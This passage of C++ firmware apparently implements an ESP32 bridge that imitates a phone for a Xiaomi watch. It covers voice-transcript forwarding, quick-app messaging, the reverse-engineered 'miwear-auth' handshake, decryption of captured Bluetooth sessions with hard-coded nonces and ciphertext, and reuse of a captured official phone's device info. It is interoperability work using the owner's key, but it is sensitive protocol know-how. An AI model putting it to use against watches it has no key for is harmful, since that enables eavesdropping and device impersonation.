          sendEncryptedWatchPb(sequence, encKey, partialPb, partialLength)) {
        snprintf(gXiaoAiLastPartial, sizeof(gXiaoAiLastPartial), "%s", result.text);
        ++gXiaoAiPartialSentCount;
        markXiaoAiProgress("partial_transcript");
        Serial.printf("XIAOAI_TRANSCRIPT_PARTIAL_SENT session=%lu event=1 bytes=%u text_bytes=%u\n",
                      static_cast<unsigned long>(result.sessionId), static_cast<unsigned>(partialLength),
                      static_cast<unsigned>(strlen(result.text)));
      }
      continue;
    }

    // The official phone sends a 15-byte state=0 packet, then the same
    // transcript with final=1.  This lifecycle is now confirmed by the HCI
    // capture; only the later assistant-answer/TTS events remain unresolved.
    uint8_t statePb[32]{}; size_t stateLength = 0;
    if (buildXiaoAiState(0, statePb, sizeof(statePb), stateLength)) {
      const bool stateOk = sendEncryptedWatchPb(sequence, encKey, statePb, stateLength);
      Serial.printf("XIAOAI_STATE_FINALIZING_SENT ok=%s state=0 bytes=%u confirmed_shape=true\n",
                    stateOk ? "true" : "false", static_cast<unsigned>(stateLength));
      if (stateOk) markXiaoAiProgress("state0");
    }

    uint8_t pb[1024]{}; size_t pbLength = 0;
    if (buildXiaoAiTranscript(result.text, true, 1, pb, sizeof(pb), pbLength) &&
        sendEncryptedWatchPb(sequence, encKey, pb, pbLength)) {
      Serial.printf("XIAOAI_TRANSCRIPT_FINAL_SENT event=1 bytes=%u text_bytes=%u confirmed_shape=true\n",
                    static_cast<unsigned>(pbLength), static_cast<unsigned>(strlen(result.text)));
      gXiaoAiFinalSent = true;
      snprintf(gXiaoAiLastPartial, sizeof(gXiaoAiLastPartial), "%s", result.text);
      markXiaoAiProgress("final_transcript");
      if (chatAfterAsr) {
        gXiaoAiAwaitAssistant = true;
        Serial.printf("XIAOAI_WAIT_ASSISTANT session=%lu no_progress_timeout_ms=%lu\n",
                      static_cast<unsigned long>(result.sessionId),
                      static_cast<unsigned long>(kXiaoAiNoProgressTimeoutMs));
      } else {
        scheduleXiaoAiEnd();
      }
    } else {
      Serial.println("XIAOAI_TRANSCRIPT_FINAL_SEND_FAILED");
    }
  }
}

struct WatchAppInfo {
  uint8_t fingerprint[64]{};
  size_t fingerprintLength = 0;
  bool found = false;
};

bool buildQuickAppBasicInfo(uint8_t* output, size_t capacity, size_t& outputLength, const WatchAppInfo& app) {
  ProtoWriter writer(output, capacity);
  if (!app.found || app.fingerprintLength == 0 || !writer.putStringField(1, kHoshinoQuickAppPackage) || !writer.putBytesField(2, app.fingerprint, app.fingerprintLength)) return false;
  outputLength = writer.length();
  return true;
}

bool wrapThirdpartyWearPacket(uint32_t id, const uint8_t* thirdparty, size_t thirdpartyLength, uint8_t* output, size_t capacity, size_t& outputLength) {
  ProtoWriter writer(output, capacity);
  if (!writer.putVarint((1 << 3) | 0) || !writer.putVarint(20) || !writer.putVarint((2 << 3) | 0) || !writer.putVarint(id) ||
      !writer.putBytesField(22, thirdparty, thirdpartyLength)) return false;
  outputLength = writer.length();
  return true;
}

bool buildQuickAppListRequest(uint8_t* output, size_t capacity, size_t& outputLength) {
  ProtoWriter writer(output, capacity);
  if (!writer.putVarint((1 << 3) | 0) || !writer.putVarint(20) || !writer.putVarint((2 << 3) | 0) || !writer.putVarint(0)) return false;
  outputLength = writer.length();
  return true;
}

bool buildQuickAppStatus(const WatchAppInfo& app, uint8_t* output, size_t capacity, size_t& outputLength) {
  uint8_t basic[192]; size_t basicLength = 0;
  if (!buildQuickAppBasicInfo(basic, sizeof(basic), basicLength, app)) return false;
  uint8_t phoneStatus[224]; ProtoWriter phoneWriter(phoneStatus, sizeof(phoneStatus));
  if (!phoneWriter.putBytesField(1, basic, basicLength) || !phoneWriter.putVarint((2 << 3) | 0) || !phoneWriter.putVarint(1)) return false;
  uint8_t thirdparty[256]; ProtoWriter thirdWriter(thirdparty, sizeof(thirdparty));
  if (!thirdWriter.putBytesField(8, phoneStatus, phoneWriter.length())) return false;
  return wrapThirdpartyWearPacket(7, thirdparty, thirdWriter.length(), output, capacity, outputLength);
}

bool buildQuickAppLaunch(const WatchAppInfo& app, uint8_t* output, size_t capacity, size_t& outputLength) {
  uint8_t basic[192]; size_t basicLength = 0;
  if (!buildQuickAppBasicInfo(basic, sizeof(basic), basicLength, app)) return false;
  uint8_t launch[224]; ProtoWriter launchWriter(launch, sizeof(launch));
  if (!launchWriter.putBytesField(1, basic, basicLength) || !launchWriter.putStringField(2, "")) return false;
  uint8_t thirdparty[256]; ProtoWriter thirdWriter(thirdparty, sizeof(thirdparty));
  if (!thirdWriter.putBytesField(6, launch, launchWriter.length())) return false;
  return wrapThirdpartyWearPacket(4, thirdparty, thirdWriter.length(), output, capacity, outputLength);
}

bool buildQuickAppMessage(const WatchAppInfo& app, const uint8_t* content, size_t contentLength, uint8_t* output, size_t capacity, size_t& outputLength) {
  if (!ensureAppScratchBuffers()) return false;
  uint8_t basic[192]; size_t basicLength = 0;
  if (!buildQuickAppBasicInfo(basic, sizeof(basic), basicLength, app)) return false;
  ProtoWriter messageWriter(gQuickAppMessageScratch, kSppV2PayloadMax);
  if (!messageWriter.putBytesField(1, basic, basicLength) || !messageWriter.putBytesField(2, content, contentLength)) return false;
  ProtoWriter thirdWriter(gQuickAppThirdpartyScratch, kSppV2PayloadMax);
  if (!thirdWriter.putBytesField(9, gQuickAppMessageScratch, messageWriter.length())) return false;
  return wrapThirdpartyWearPacket(8, gQuickAppThirdpartyScratch, thirdWriter.length(), output, capacity, outputLength);
}

bool parseSecretHex(String value, uint8_t output[16]) {
  value.trim();
  if (value.length() != 32) return false;
  // 自动纠正常见输入错误：O→0, o→0, l→1, I→1, S→5, B→8
  // 这些是手机输入法容易混淆的字符
  for (size_t i = 0; i < value.length(); ++i) {
    switch (value[i]) {
      case 'O': case 'o': value[i] = '0'; break;
      case 'l': value[i] = '1'; break;
      case 'I': value[i] = '1'; break;
      case 'S': value[i] = '5'; break;
      case 'B': value[i] = '8'; break;
      default: break;
    }
  }
  for (size_t i = 0; i < 16; ++i) {
    const char high = value[i * 2], low = value[i * 2 + 1];
    if (!isxdigit(static_cast<unsigned char>(high)) || !isxdigit(static_cast<unsigned char>(low))) return false;
    output[i] = static_cast<uint8_t>((hexNibble(high) << 4) | hexNibble(low));
  }
  return true;
}

bool buildStep3(const uint8_t secret[16], const uint8_t phoneNonce[16], const uint8_t watchNonce[16], const uint8_t watchHmac[32], uint8_t output[160], size_t& outputLength, uint8_t sessionDecKey[16] = nullptr, uint8_t sessionEncKey[16] = nullptr, const uint8_t* deviceInfoOverride = nullptr, size_t deviceInfoOverrideLength = 0) {
  uint8_t transcript[32], hmacKey[32], expansion[64], input[44], confirmation[32], encryptedNonces[32], encryptionNonce[12], deviceInfo[48], encryptedInfo[52];
  memcpy(transcript, phoneNonce, 16); memcpy(transcript + 16, watchNonce, 16);
  if (!hmacSha256(transcript, sizeof(transcript), secret, 16, hmacKey)) return false;
  static constexpr uint8_t kAuthLabel[] = {'m','i','w','e','a','r','-','a','u','t','h'};
  memcpy(input, kAuthLabel, sizeof(kAuthLabel)); input[sizeof(kAuthLabel)] = 1;
  if (!hmacSha256(hmacKey, sizeof(hmacKey), input, sizeof(kAuthLabel) + 1, expansion)) return false;
  memcpy(input, expansion, 32); memcpy(input + 32, kAuthLabel, sizeof(kAuthLabel)); input[43] = 2;
  if (!hmacSha256(hmacKey, sizeof(hmacKey), input, sizeof(input), expansion + 32)) return false;
  uint8_t confirmationInput[32];
  memcpy(confirmationInput, watchNonce, 16); memcpy(confirmationInput + 16, phoneNonce, 16);
  if (!hmacSha256(expansion, 16, confirmationInput, sizeof(confirmationInput), confirmation) || memcmp(confirmation, watchHmac, 32) != 0) return false;
  if (sessionDecKey) memcpy(sessionDecKey, expansion, 16);
  if (sessionEncKey) memcpy(sessionEncKey, expansion + 16, 16);
  if (!hmacSha256(expansion + 16, 16, transcript, sizeof(transcript), encryptedNonces)) return false;
  size_t infoLength = 0;
  if (deviceInfoOverride && deviceInfoOverrideLength > 0 &&
      deviceInfoOverrideLength <= sizeof(deviceInfo)) {
    memcpy(deviceInfo, deviceInfoOverride, deviceInfoOverrideLength);
    infoLength = deviceInfoOverrideLength;
  } else {
    const char kPhoneName[] = "Hoshino-Bridge";
    deviceInfo[infoLength++] = 0x08; deviceInfo[infoLength++] = 0;
    deviceInfo[infoLength++] = 0x15; deviceInfo[infoLength++] = 0x00; deviceInfo[infoLength++] = 0x00; deviceInfo[infoLength++] = 0x10; deviceInfo[infoLength++] = 0x42;
    deviceInfo[infoLength++] = 0x1a; deviceInfo[infoLength++] = sizeof(kPhoneName) - 1; memcpy(deviceInfo + infoLength, kPhoneName, sizeof(kPhoneName) - 1); infoLength += sizeof(kPhoneName) - 1;
    deviceInfo[infoLength++] = 0x20; deviceInfo[infoLength++] = 0xe0; deviceInfo[infoLength++] = 0x01;
    deviceInfo[infoLength++] = 0x2a; deviceInfo[infoLength++] = 0x02; deviceInfo[infoLength++] = 'Z'; deviceInfo[infoLength++] = 'H';
  }
  memcpy(encryptionNonce, expansion + 36, 4); memset(encryptionNonce + 4, 0, 8);
  mbedtls_ccm_context ccm; mbedtls_ccm_init(&ccm);
  const int setKeyResult = mbedtls_ccm_setkey(&ccm, MBEDTLS_CIPHER_ID_AES, expansion + 16, 128);
  const int encryptResult = setKeyResult == 0 ? mbedtls_ccm_encrypt_and_tag(&ccm, infoLength, encryptionNonce, sizeof(encryptionNonce), nullptr, 0, deviceInfo, encryptedInfo, encryptedInfo + infoLength, 4) : -1;
  mbedtls_ccm_free(&ccm);
  if (encryptResult != 0) return false;
  // Command.auth(field3) -> Auth.authStep3(field32) -> {
  //   encryptedNonces(field1, 32B),
  //   encryptedDeviceInfo(field2, infoLength + 4B CCM tag)
  // }
  // The old implementation hard-coded 73/70, which was only valid for the
  // 30-byte Hoshino-Bridge DeviceInfo. Round-4 official DeviceInfo is 28B,
  // therefore its correct lengths are 71/68. Build them dynamically.
  const size_t encryptedInfoLength = infoLength + 4u;
  const size_t authStep3BodyLength =
      2u + 32u +                  // field1 tag+len + encryptedNonces
      2u + encryptedInfoLength;   // field2 tag+len + encryptedDeviceInfo
  const size_t authMessageLength =
      2u + 1u + authStep3BodyLength;  // field32 tag (2B) + 1B varint length

  if (encryptedInfoLength >= 128u ||
      authStep3BodyLength >= 128u ||
      authMessageLength >= 128u) {
    return false;
  }

  size_t cursor = 0;
  output[cursor++] = 0x08; output[cursor++] = 1;
  output[cursor++] = 0x10; output[cursor++] = 27;
  output[cursor++] = 0x1a;
  output[cursor++] = static_cast<uint8_t>(authMessageLength);

  output[cursor++] = 0x82; output[cursor++] = 0x02;
  output[cursor++] = static_cast<uint8_t>(authStep3BodyLength);

  output[cursor++] = 0x0a; output[cursor++] = 32;
  memcpy(output + cursor, encryptedNonces, 32); cursor += 32;

  output[cursor++] = 0x12;
  output[cursor++] = static_cast<uint8_t>(encryptedInfoLength);
  memcpy(output + cursor, encryptedInfo, encryptedInfoLength);
  cursor += encryptedInfoLength;

  outputLength = cursor;
  Serial.printf("WATCH_AUTH_STEP3_LAYOUT info=%u encrypted_info=%u inner=%u auth=%u total=%u\n",
                static_cast<unsigned>(infoLength),
                static_cast<unsigned>(encryptedInfoLength),
                static_cast<unsigned>(authStep3BodyLength),
                static_cast<unsigned>(authMessageLength),
                static_cast<unsigned>(outputLength));
  mbedtls_platform_zeroize(transcript, sizeof(transcript)); mbedtls_platform_zeroize(hmacKey, sizeof(hmacKey)); mbedtls_platform_zeroize(expansion, sizeof(expansion)); mbedtls_platform_zeroize(input, sizeof(input)); mbedtls_platform_zeroize(confirmation, sizeof(confirmation)); mbedtls_platform_zeroize(encryptedNonces, sizeof(encryptedNonces)); mbedtls_platform_zeroize(encryptionNonce, sizeof(encryptionNonce)); mbedtls_platform_zeroize(deviceInfo, sizeof(deviceInfo)); mbedtls_platform_zeroize(encryptedInfo, sizeof(encryptedInfo));
  return true;
}

bool aes128CtrCrypt(const uint8_t key[16], uint8_t* bytes, size_t length) {
  uint8_t nonceCounter[16], streamBlock[16]{};
  size_t offset = 0;
  memcpy(nonceCounter, key, sizeof(nonceCounter));
  mbedtls_aes_context aes; mbedtls_aes_init(&aes);
  const int setKeyResult = mbedtls_aes_setkey_enc(&aes, key, 128);
  const int cryptResult = setKeyResult == 0 ? mbedtls_aes_crypt_ctr(&aes, length, &offset, nonceCounter, streamBlock, bytes, bytes) : -1;
  mbedtls_aes_free(&aes);
  mbedtls_platform_zeroize(nonceCounter, sizeof(nonceCounter));
  mbedtls_platform_zeroize(streamBlock, sizeof(streamBlock));
  return cryptResult == 0;
}

bool sendEncryptedWatchChannel(uint8_t& sequence, const uint8_t key[16],
                               uint8_t channel, uint8_t opcode,
                               const uint8_t* data, size_t dataLength) {
  if (dataLength + 2 > kSppV2PayloadMax) return false;
  if (!ensureScratchBuffers()) return false;
  uint8_t* payload = gEncryptedPayloadScratch;
  payload[0] = channel;
  payload[1] = opcode;
  memcpy(payload + 2, data, dataLength);
  if (!aes128CtrCrypt(key, payload + 2, dataLength)) return false;
  const bool sent = writeSppV2Frame(3, sequence++, payload, dataLength + 2);
  mbedtls_platform_zeroize(payload, dataLength + 2);
  return sent;
}

bool sendEncryptedWatchPb(uint8_t& sequence, const uint8_t key[16], const uint8_t* pb, size_t pbLength) {
  return sendEncryptedWatchChannel(sequence, key, 1, 2, pb, pbLength);
}

// Derive only the normal-session CTR keys for an already-captured auth
// transcript.  This is intentionally smaller than buildStep3(): no CCM,
// deviceInfo or Step3 payload is built, keeping the 6144-byte WROOM watch-task
// stack comfortable.
bool deriveCapturedSessionKeysOnly(const uint8_t secret[16],
                                   const uint8_t phoneNonce[16],
                                   const uint8_t watchNonce[16],
                                   const uint8_t watchHmac[32],
                                   uint8_t sessionDecKey[16],
                                   uint8_t sessionEncKey[16]) {
  uint8_t transcript[32]{};
  uint8_t hmacKey[32]{};
  uint8_t expansion[64]{};
  uint8_t input[44]{};
  uint8_t confirmation[32]{};
  uint8_t confirmationInput[32]{};

  memcpy(transcript, phoneNonce, 16);
  memcpy(transcript + 16, watchNonce, 16);
  if (!hmacSha256(transcript, sizeof(transcript), secret, 16, hmacKey)) return false;

  static constexpr uint8_t kAuthLabel[] = {'m','i','w','e','a','r','-','a','u','t','h'};
  memcpy(input, kAuthLabel, sizeof(kAuthLabel));
  input[sizeof(kAuthLabel)] = 1;
  if (!hmacSha256(hmacKey, sizeof(hmacKey), input, sizeof(kAuthLabel) + 1, expansion)) return false;

  memcpy(input, expansion, 32);
  memcpy(input + 32, kAuthLabel, sizeof(kAuthLabel));
  input[43] = 2;
  if (!hmacSha256(hmacKey, sizeof(hmacKey), input, sizeof(input), expansion + 32)) return false;

  memcpy(confirmationInput, watchNonce, 16);
  memcpy(confirmationInput + 16, phoneNonce, 16);
  const bool ok = hmacSha256(expansion, 16, confirmationInput, sizeof(confirmationInput), confirmation) &&
                  memcmp(confirmation, watchHmac, 32) == 0;
  if (ok) {
    memcpy(sessionDecKey, expansion, 16);
    memcpy(sessionEncKey, expansion + 16, 16);
  }

  mbedtls_platform_zeroize(transcript, sizeof(transcript));
  mbedtls_platform_zeroize(hmacKey, sizeof(hmacKey));
  mbedtls_platform_zeroize(expansion, sizeof(expansion));
  mbedtls_platform_zeroize(input, sizeof(input));
  mbedtls_platform_zeroize(confirmation, sizeof(confirmation));
  mbedtls_platform_zeroize(confirmationInput, sizeof(confirmationInput));
  return ok;
}

// Compatibility path from the published Hoshino Round-4 implementation.
// It is used only when the current AuthKey authenticates the captured record;
// callers must retain a fresh DeviceInfo fallback for every other watch/key.
bool decryptRound4CapturedAuthDeviceInfo(const uint8_t secret[16],
                                         uint8_t output[48],
                                         size_t& outputLength) {
  static constexpr uint8_t kPhoneNonce[16] = {
      0x7e,0xef,0x3c,0x2c,0xf5,0xf3,0xb2,0x71,0xb7,0xce,0x7f,0x69,0x1c,0x78,0xf1,0x38};
  static constexpr uint8_t kWatchNonce[16] = {
      0xdd,0x21,0xa3,0x09,0x4e,0xe7,0x02,0x05,0x72,0xff,0x14,0x57,0xaf,0xa9,0xd0,0x39};
  static constexpr uint8_t kWatchHmac[32] = {
      0x30,0xb5,0xc4,0x55,0xe8,0xc5,0x9f,0x9d,0xbb,0xc5,0xce,0x33,0x59,0x4b,0xee,0x00,
      0x0c,0x59,0x5b,0x7b,0xbe,0x0f,0x83,0xe0,0xe9,0xd0,0x4c,0xa6,0x9f,0xac,0xae,0x49};
  static constexpr uint8_t kEncryptedInfoAndTag[32] = {
      0x3e,0x44,0x09,0xa4,0x00,0x82,0xb3,0x0e,0x99,0xe8,0xef,0xb0,0x4e,0x4f,0x7e,0xbf,
      0x10,0xc0,0x80,0x02,0x1e,0xcf,0xab,0xd5,0x05,0x60,0x5d,0x4f,0x58,0xb8,0x62,0x69};

  constexpr size_t kPlainLength = sizeof(kEncryptedInfoAndTag) - 4;
  uint8_t capturedDecKey[16]{};
  uint8_t capturedEncKey[16]{};
  uint8_t nonce[12]{};
  bool ok = deriveCapturedSessionKeysOnly(secret, kPhoneNonce, kWatchNonce, kWatchHmac,
                                          capturedDecKey, capturedEncKey);
  if (ok) {
    uint8_t transcript[32]{};
    uint8_t hmacKey[32]{};
    uint8_t expansion[64]{};
    uint8_t input[44]{};
    memcpy(transcript, kPhoneNonce, 16);
    memcpy(transcript + 16, kWatchNonce, 16);
    ok = hmacSha256(transcript, sizeof(transcript), secret, 16, hmacKey);
    static constexpr uint8_t kAuthLabel[] = {'m','i','w','e','a','r','-','a','u','t','h'};
    if (ok) {
      memcpy(input, kAuthLabel, sizeof(kAuthLabel));
      input[sizeof(kAuthLabel)] = 1;
      ok = hmacSha256(hmacKey, sizeof(hmacKey), input, sizeof(kAuthLabel) + 1, expansion);
    }
    if (ok) {
      memcpy(input, expansion, 32);
      memcpy(input + 32, kAuthLabel, sizeof(kAuthLabel));
      input[43] = 2;
      ok = hmacSha256(hmacKey, sizeof(hmacKey), input, sizeof(input), expansion + 32);
    }
    if (ok) memcpy(nonce, expansion + 36, 4);
    mbedtls_platform_zeroize(transcript, sizeof(transcript));
    mbedtls_platform_zeroize(hmacKey, sizeof(hmacKey));
    mbedtls_platform_zeroize(expansion, sizeof(expansion));
    mbedtls_platform_zeroize(input, sizeof(input));
  }

  if (ok) {
    mbedtls_ccm_context ccm;
    mbedtls_ccm_init(&ccm);
    const int setKeyResult = mbedtls_ccm_setkey(&ccm, MBEDTLS_CIPHER_ID_AES, capturedEncKey, 128);
    const int decryptResult = setKeyResult == 0
        ? mbedtls_ccm_auth_decrypt(&ccm, kPlainLength, nonce, sizeof(nonce), nullptr, 0,
                                   kEncryptedInfoAndTag, output,
                                   kEncryptedInfoAndTag + kPlainLength, 4)
        : -1;
    mbedtls_ccm_free(&ccm);
    ok = decryptResult == 0;
  }

  if (ok) {
    outputLength = kPlainLength;
    ok = outputLength >= 7 && output[0] == 0x08 && output[2] == 0x15;
  }
  if (!ok) {
    outputLength = 0;
    mbedtls_platform_zeroize(output, 48);
  }
  mbedtls_platform_zeroize(capturedDecKey, sizeof(capturedDecKey));
  mbedtls_platform_zeroize(capturedEncKey, sizeof(capturedEncKey));
  mbedtls_platform_zeroize(nonce, sizeof(nonce));
  return ok;
}

// Verified Round-4 CompanionDevice protobuf plaintext.  This is never sent
// directly: buildStep3() AES-CCM encrypts it with the keys and nonce derived
// from the current watch AuthKey and current authentication session.
static constexpr uint8_t kRound4CompatibleDeviceInfo[] = {
    0x08,0x00,0x15,0x00,0x00,0x10,0x42,
    0x1a,0x0a,'2','5','0','9','8','P','N','5','A','C',
    0x20,0xfe,0xbd,0xdc,0x0d,0x2a,0x02,'C','N',
};

// Decrypt the exact 137-byte type23/id3 template captured from the current
// Xiaomi 17 Pro Round-4 session. The long-term Auth Key is never printed.
bool decryptRound4Type23Template(const uint8_t secret[16], uint8_t output[137]) {
  static constexpr uint8_t kPhoneNonce[16] = {
      0x7e,0xef,0x3c,0x2c,0xf5,0xf3,0xb2,0x71,0xb7,0xce,0x7f,0x69,0x1c,0x78,0xf1,0x38};
  static constexpr uint8_t kWatchNonce[16] = {
      0xdd,0x21,0xa3,0x09,0x4e,0xe7,0x02,0x05,0x72,0xff,0x14,0x57,0xaf,0xa9,0xd0,0x39};
  static constexpr uint8_t kWatchHmac[32] = {
      0x30,0xb5,0xc4,0x55,0xe8,0xc5,0x9f,0x9d,0xbb,0xc5,0xce,0x33,0x59,0x4b,0xee,0x00,
      0x0c,0x59,0x5b,0x7b,0xbe,0x0f,0x83,0xe0,0xe9,0xd0,0x4c,0xa6,0x9f,0xac,0xae,0x49};

  // Phone -> Watch seq13, channel=1/opcode=2, ciphertext only (137 bytes).
  static constexpr uint8_t kType23Id3Cipher[137] = {
      0x93,0xe7,0x2e,0x56,0x9b,0x39,0xeb,0x9f,0x19,0xcc,0x02,0x9b,0x99,0x16,0x91,0xfe,
      0x37,0x85,0x59,0xd8,0x58,0x24,0xa0,0xda,0x23,0xd0,0x0f,0xa8,0x89,0xdc,0x12,0xc4,
      0x0b,0x78,0xbc,0x0f,0x9d,0x3b,0x72,0x69,0x12,0xe9,0x96,0x18,0x6b,0xb9,0xe3,0x34,
      0xd6,0xab,0x8c,0x0f,0x1f,0xe0,0x7d,0x08,0x6e,0xfd,0xd1,0x05,0xbc,0x15,0x2d,0xf7,
      0xe7,0x4a,0x81,0xd9,0x78,0x4f,0x60,0xfd,0xd8,0xd2,0x72,0x4c,0x9e,0x93,0x38,0xe3,
      0x5a,0x2d,0x6c,0x3e,0xe5,0xf1,0xd4,0x54,0xea,0x1f,0xd8,0xa2,0x82,0x08,0x5e,0x3d,
      0x97,0x95,0xf8,0x5b,0x43,0xb2,0xed,0x56,0xf4,0x45,0x5a,0xd4,0x46,0x3d,0x16,0x5b,
      0x40,0xa7,0x8f,0x40,0x1a,0xd7,0x3e,0x14,0x7f,0xf0,0xcb,0xc4,0x49,0x26,0x64,0x8c,
      0x37,0x73,0xe8,0x9c,0x8d,0x3c,0xea,0xce,0x36};

  uint8_t capturedDecKey[16]{};
  uint8_t capturedEncKey[16]{};
  bool ok = deriveCapturedSessionKeysOnly(secret, kPhoneNonce, kWatchNonce, kWatchHmac,
                                          capturedDecKey, capturedEncKey);
  if (ok) {
    memcpy(output, kType23Id3Cipher, sizeof(kType23Id3Cipher));
    ok = aes128CtrCrypt(capturedEncKey, output, sizeof(kType23Id3Cipher));
  }
  if (ok) {
    ok = output[0] == 0x08 && output[1] == 0x17 &&
         output[2] == 0x10 && output[3] == 0x03 &&
         output[4] == 0xca && output[5] == 0x01;
  }

  mbedtls_platform_zeroize(capturedDecKey, sizeof(capturedDecKey));
  mbedtls_platform_zeroize(capturedEncKey, sizeof(capturedEncKey));
  if (!ok) mbedtls_platform_zeroize(output, 137);
  return ok;
}

// One-shot offline extractor for the official Round-3 phone capture.
// Uses the Watch Auth Key already stored in Preferences. The key is never printed.
// No Bluetooth connection is required for this command.
void dumpRound3BootstrapPlaintext() {
  static constexpr uint8_t kPhoneNonce[16] = {
      0xaa,0xd7,0x4e,0x3d,0x63,0x89,0xe4,0x0b,0xb9,0x3a,0xd8,0x54,0x9e,0xa9,0xec,0x84};
  static constexpr uint8_t kWatchNonce[16] = {
      0xcf,0x75,0xbc,0x5f,0xb8,0x04,0xc5,0x47,0x14,0xfe,0x6e,0x03,0xdb,0xb0,0x68,0x7a};
  static constexpr uint8_t kWatchHmac[32] = {
      0x8b,0x5b,0x85,0xd0,0xa3,0xd5,0xb8,0x42,0x4e,0x84,0x69,0xb5,0x8a,0x32,0xfb,0xd9,
      0x96,0x16,0x90,0x62,0x57,0x5f,0xbc,0x42,0x20,0xfb,0xa2,0xb5,0xb9,0x88,0x49,0xc9};

  // Phone -> Watch ch1/op2 ciphertext only (01 02 channel/opcode are intentionally excluded).
  static constexpr uint8_t kType8Id52Cipher[55] = {
      0x91,0xe6,0xd3,0xaa,0xfc,0x32,0xa3,0x3e,0x50,0x0e,0x8f,0xa4,0x0c,0x3b,0x23,0x0d,
      0xe0,0xe2,0xbc,0xfe,0x7b,0x18,0x75,0x0e,0x60,0x0c,0x0f,0x1f,0x99,0x46,0x2e,0xee,
      0x86,0xaf,0x25,0xa8,0xd3,0xe1,0xcd,0x38,0x06,0x9c,0x6f,0xaa,0x7d,0xef,0xd9,0xcc,
      0xc7,0xab,0xd0,0xbc,0x5a,0x20,0xf9};
  static constexpr uint8_t kType23Id3Cipher[111] = {
      0x91,0xf9,0xd3,0x9d,0x64,0x02,0x29,0x2e,0x18,0x0e,0xe2,0xa4,0x0e,0x39,0xb0,0x8b,
      0x8d,0x99,0x61,0xe5,0x2e,0x75,0x18,0x79,0x19,0xf3,0x80,0x42,0xe8,0x9e,0x43,0xe8,
      0x6a,0x2f,0xb2,0x5f,0xb4,0xe1,0x2a,0xa9,0x51,0x98,0xf1,0x1a,0x55,0xa6,0xd3,0xde,
      0x47,0x76,0xdb,0xb1,0x87,0xbf,0xd7,0xb5,0x43,0xbf,0x1f,0x73,0xfa,0x16,0xb2,0x2f,
      0xa4,0x7e,0x8e,0xea,0x5b,0x75,0x91,0xf7,0xc3,0x8a,0x2a,0x73,0x39,0x5d,0xb3,0x5e,
      0x7c,0x5f,0x87,0x1c,0x94,0x10,0x68,0x0a,0x30,0x27,0x5a,0xd8,0x6f,0xee,0x60,0x69,
      0xe1,0xb5,0x4b,0xde,0x56,0x28,0xa6,0xcd,0xfa,0x19,0xbd,0x89,0xe2,0x4f,0x4a};

  uint8_t secret[16]{}, step3[160]{}, sessionDecKey[16]{}, sessionEncKey[16]{};
  size_t step3Length = 0;
  if (!parseSecretHex(watchAuthKey, secret)) {
    Serial.println("ROUND3_DECRYPT_FAIL reason=watch_auth_missing_or_invalid");
    return;
  }
  if (!buildStep3(secret, kPhoneNonce, kWatchNonce, kWatchHmac,
                  step3, step3Length, sessionDecKey, sessionEncKey)) {
    Serial.println("ROUND3_DECRYPT_FAIL reason=auth_key_does_not_match_round3_capture");
    mbedtls_platform_zeroize(secret, sizeof(secret));
    mbedtls_platform_zeroize(step3, sizeof(step3));
    return;
  }

  uint8_t type8[sizeof(kType8Id52Cipher)]{};
  uint8_t type23[sizeof(kType23Id3Cipher)]{};
  memcpy(type8, kType8Id52Cipher, sizeof(type8));
  memcpy(type23, kType23Id3Cipher, sizeof(type23));
  const bool ok8 = aes128CtrCrypt(sessionEncKey, type8, sizeof(type8));
  const bool ok23 = aes128CtrCrypt(sessionEncKey, type23, sizeof(type23));
  const bool prefix8 = ok8 && sizeof(type8) >= 4 && type8[0] == 0x08 && type8[1] == 0x08 && type8[2] == 0x10 && type8[3] == 0x34;
  const bool prefix23 = ok23 && sizeof(type23) >= 4 && type23[0] == 0x08 && type23[1] == 0x17 && type23[2] == 0x10 && type23[3] == 0x03;

  if (prefix8 && prefix23) {
    Serial.printf("TYPE8_52_HEX=%s\n", hexBytes(type8, sizeof(type8)).c_str());
    Serial.printf("TYPE23_3_HEX=%s\n", hexBytes(type23, sizeof(type23)).c_str());
    Serial.println("ROUND3_DECRYPT_OK auth_valid=true key_not_printed=true");
  } else {
    Serial.printf("ROUND3_DECRYPT_FAIL reason=plaintext_prefix_mismatch type8=%s type23=%s\n",
                  prefix8 ? "ok" : "bad", prefix23 ? "ok" : "bad");
  }

  mbedtls_platform_zeroize(secret, sizeof(secret));
  mbedtls_platform_zeroize(step3, sizeof(step3));
  mbedtls_platform_zeroize(sessionDecKey, sizeof(sessionDecKey));
  mbedtls_platform_zeroize(sessionEncKey, sizeof(sessionEncKey));
  mbedtls_platform_zeroize(type8, sizeof(type8));
  mbedtls_platform_zeroize(type23, sizeof(type23));
}

bool decryptWatchPb(SppV2Frame& frame, const uint8_t key[16], const uint8_t*& pb, size_t& pbLength) {
  if (frame.type != 3 || frame.payloadLength < 3 || frame.payload[0] != 1 || frame.payload[1] != 2) return false;
  pbLength = frame.payloadLength - 2;
  if (!aes128CtrCrypt(key, frame.payload + 2, pbLength)) return false;
  pb = frame.payload + 2;
  return true;
}

bool parseQuickAppList(const uint8_t* pb, size_t pbLength, WatchAppInfo& app) {
  uint32_t type = 0, id = 0;
  const uint8_t* thirdparty = nullptr; size_t thirdpartyLength = 0;
  if (!protoVarintField(pb, pbLength, 1, type) || !protoVarintField(pb, pbLength, 2, id) || type != 20 || id != 0 ||
      !protoBytesField(pb, pbLength, 22, thirdparty, thirdpartyLength)) return false;
  const uint8_t* list = nullptr; size_t listLength = 0;
  if (!protoBytesField(thirdparty, thirdpartyLength, 1, list, listLength)) return false;
  size_t cursor = 0;
  while (cursor < listLength) {
    uint32_t tag = 0, itemLength = 0;
    if (!readProtoVarint(list, listLength, cursor, tag)) return false;
    if ((tag >> 3) != 1 || (tag & 7) != 2) {
      if (!skipProtoField(list, listLength, cursor, tag & 7)) return false;
      continue;
    }
    if (!readProtoVarint(list, listLength, cursor, itemLength) || itemLength > listLength - cursor) return false;
    const uint8_t* item = list + cursor; cursor += itemLength;
    const uint8_t* packageName = nullptr; size_t packageNameLength = 0;
    const uint8_t* fingerprint = nullptr; size_t fingerprintLength = 0;
    if (!protoBytesField(item, itemLength, 1, packageName, packageNameLength) || !protoBytesField(item, itemLength, 2, fingerprint, fingerprintLength)) continue;
    if (packageNameLength == strlen(kHoshinoQuickAppPackage) && memcmp(packageName, kHoshinoQuickAppPackage, packageNameLength) == 0 && fingerprintLength > 0 && fingerprintLength <= sizeof(app.fingerprint)) {
      memcpy(app.fingerprint, fingerprint, fingerprintLength);
      app.fingerprintLength = fingerprintLength;
      app.found = true;
      return true;
    }
  }
  return false;
}

bool parseQuickAppMessage(const uint8_t* pb, size_t pbLength, const uint8_t*& content, size_t& contentLength) {
  uint32_t type = 0, id = 0;
